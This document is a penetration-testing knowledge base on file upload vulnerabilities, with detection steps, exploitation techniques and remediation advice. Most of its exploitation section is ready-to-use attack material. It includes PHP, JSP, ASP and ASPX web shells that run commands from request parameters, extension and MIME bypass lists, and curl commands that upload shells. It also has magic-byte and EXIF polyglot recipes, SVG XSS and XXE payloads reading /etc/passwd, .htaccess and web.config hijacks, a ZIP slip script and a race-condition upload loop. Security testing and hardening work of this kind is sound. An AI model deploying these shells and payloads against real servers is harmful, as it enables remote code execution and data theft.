# File Upload Vulnerability Knowledge Base

## Overview

File upload vulnerabilities occur when a web application allows users to upload files without adequately validating file type, content, size, or name. Attackers can upload malicious files (web shells, malware) to achieve remote code execution, deface websites, or compromise other users.

- **OWASP Classification**: A04:2021 - Insecure Design
- **Common Targets**: Avatar/profile picture uploads, document upload features, CMS media managers, file sharing platforms, resume/attachment uploads
- **Severity**: High to Critical (CVSS 7.0-9.8)
- **Impact**: Remote code execution via webshell, stored XSS, denial of service, server compromise

## Detection Methods

### Manual Testing

1. **Upload a legitimate file** and observe the response (file path, URL, file name handling)
2. **Upload a file with executable extension** (.php, .jsp, .asp) and check if it is accepted
3. **Upload a file with double extension** (shell.php.jpg) and check handling
4. **Upload a file with manipulated Content-Type** header
5. **Upload a file with embedded code** inside an image (polyglot)

### Automated Detection

```bash
# Upload scanner using Burp Suite Intruder
# Set up intruder with file extension and content-type wordlists

# fuxploider - automated file upload vulnerability scanner
python3 fuxploider.py --url "http://target.com/upload" --not-regex "error"

# Manual with curl
curl -X POST "http://target.com/upload" -F "file=@shell.php" -v

# Nuclei upload templates
nuclei -u "http://target.com" -t file-upload/ -silent
```

### Judgment Criteria

- Server accepts files with executable extensions
- Uploaded files are accessible and execute server-side code
- File type validation is only client-side (JavaScript)
- Server returns the path/URL of uploaded files
- No content-type validation or content scanning

## Exploitation Techniques

### Web Shell Payloads

```php
<!-- Minimal PHP webshell -->
<?php system($_GET['c']); ?>

<!-- One-liner PHP -->
<?php echo shell_exec($_GET['c']); ?>

<!-- More functional PHP shell -->
<?php
if(isset($_REQUEST['c'])){
    echo "<pre>".shell_exec($_REQUEST['c'])."</pre>";
}
?>

<!-- PHP webshell with file manager -->
<?php
if(isset($_GET['c'])) echo shell_exec($_GET['c']);
if(isset($_GET['r'])) echo file_get_contents($_GET['r']);
if(isset($_GET['w'])&&isset($_GET['d'])) file_put_contents($_GET['w'],$_GET['d']);
?>
```

```jsp
<!-- JSP webshell -->
<%@ page import="java.util.*,java.io.*"%>
<%
if (request.getParameter("c") != null) {
    Process p = Runtime.getRuntime().exec(request.getParameter("c"));
    InputStream is = p.getInputStream();
    Scanner s = new Scanner(is).useDelimiter("\\A");
    out.println(s.hasNext() ? s.next() : "");
}
%>
```

```asp
<!-- ASP webshell -->
<%
If Request("c") <> "" Then
    Dim oS: Set oS = CreateObject("WSCRIPT.SHELL")
    Dim oE: Set oE = oS.Exec(Request("c"))
    Response.Write(oE.StdOut.ReadAll)
End If
%>

<!-- ASPX webshell -->
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
if (Request["c"] != null) {
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + Request["c"];
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
}
%>
```

### Extension Bypass Techniques

```
# PHP alternatives
.php     .php3    .php4    .php5    .php7    .phtml
.phps    .pht     .phar    .inc     .pgif    .shtml

# ASP/ASPX alternatives
.asp     .aspx    .asa     .cer     .ashx    .asmx
.ascx    .cshtml  .vbhtml  .svc

# JSP alternatives
.jsp     .jspx    .jsw     .jsv     .jspf    .war

# Other executable extensions
.cgi     .pl      .py      .rb      .sh

# Double extensions
shell.php.jpg
shell.php.png
shell.php.txt
shell.php.pdf

# Null byte injection (legacy servers)
shell.php%00.jpg
shell.php\x00.jpg

# Trailing characters
shell.php.
shell.php..
shell.php...
shell.php  (trailing space)
shell.php::$DATA  (Windows NTFS alternate data stream)

# Case variation
shell.PHP
shell.Php
shell.pHp

# Reverse double extension (Apache misconfiguration)
shell.jpg.php
shell.png.php

# With semicolon (IIS)
shell.asp;.jpg
shell.aspx;.jpg
```

### Content-Type / MIME Bypass

```bash
# Upload PHP shell with image Content-Type
curl -X POST "http://target.com/upload" \
  -F "file=@shell.php;type=image/jpeg"

curl -X POST "http://target.com/upload" \
  -F "file=@shell.php;type=image/png"

curl -X POST "http://target.com/upload" \
  -F "file=@shell.php;type=image/gif"

# Common image MIME types to try
image/jpeg
image/png
image/gif
image/svg+xml
application/octet-stream
```

### Magic Bytes / File Signature Bypass

```bash
# Prepend GIF magic bytes to PHP shell
echo -n "GIF89a" > shell.php.gif
echo '<?php system($_GET["c"]); ?>' >> shell.php.gif

# Prepend JPEG magic bytes
printf '\xff\xd8\xff\xe0' > shell.php.jpg
echo '<?php system($_GET["c"]); ?>' >> shell.php.jpg

# Prepend PNG magic bytes
printf '\x89PNG\r\n\x1a\n' > shell.php.png
echo '<?php system($_GET["c"]); ?>' >> shell.php.png

# Create polyglot JPEG/PHP
exiftool -Comment='<?php system($_GET["c"]); ?>' image.jpg
mv image.jpg image.php.jpg
```

### Image with Embedded Code (Polyglot)

```bash
# Embed PHP in EXIF data
exiftool -Comment='<?php system($_GET["c"]); ?>' legitimate.jpg
# Rename to .php or use double extension

# Embed in PNG IDAT chunk (survives re-encoding)
# Use tools like png_payload_generator

# SVG with XSS
# Save as image.svg:
```

```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <script>alert(document.domain)</script>
</svg>
```

```xml
<!-- SVG with XXE -->
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

### .htaccess Upload (Apache)

```apache
# Upload .htaccess to make .jpg files execute as PHP
AddType application/x-httpd-php .jpg

# Or override handler
<FilesMatch "\.jpg$">
    SetHandler application/x-httpd-php
</FilesMatch>
```

### web.config Upload (IIS)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers>
      <add name="PHPHandler" path="*.jpg" verb="*" modules="FastCgiModule"
           scriptProcessor="C:\PHP\php-cgi.exe" resourceType="File" />
    </handlers>
  </system.webServer>
</configuration>
```

### ZIP/Archive-Based Attacks

```bash
# ZIP slip - path traversal in archive extraction
# Create a ZIP with files that extract to arbitrary paths
python3 -c "
import zipfile
with zipfile.ZipFile('evil.zip', 'w') as z:
    z.writestr('../../../var/www/html/shell.php', '<?php system(\$_GET[\"c\"]); ?>')
"

# Symlink in archive (tar)
ln -s /etc/passwd link
tar cf evil.tar link
```

### Race Condition Upload

```bash
# If the server uploads then scans, exploit the race window
# Rapidly upload and request the file before it gets deleted

# Upload in a loop
while true; do
  curl -X POST "http://target.com/upload" -F "file=@shell.php"
done &

# Simultaneously request the uploaded file
while true; do
  curl "http://target.com/uploads/shell.php?c=id"
done
```

## Verification Methods

1. **Confirm upload**: Verify the file is uploaded and accessible via URL
2. **Confirm execution**: Access the uploaded file and verify code execution (webshell responds)
3. **Test without damage**: Use `whoami` or `id` as test command, not destructive commands
4. **Evidence collection**:
   - Upload HTTP request and response
   - URL of uploaded file
   - Proof of code execution (command output)
   - File validation bypass technique used

## Remediation Suggestions

### Quick Mitigations
- Implement file extension allowlist (not blocklist)
- Validate Content-Type header AND file content (magic bytes)
- Store uploaded files outside the web root
- Rename uploaded files to random names with safe extensions
- Set proper Content-Disposition headers when serving uploaded files

### Root Cause Fixes
- Validate file content using libraries (e.g., Pillow for images, python-magic for MIME)
- Re-encode uploaded images to strip embedded code
- Serve uploaded files from a separate domain/CDN
- Use object storage (S3) instead of local filesystem
- Implement file size limits
- Scan uploads with antivirus/malware detection
- Disable script execution in upload directories (Apache: `php_flag engine off`, Nginx: no PHP handler)
- Use Content-Security-Policy headers to prevent inline script execution from uploaded content
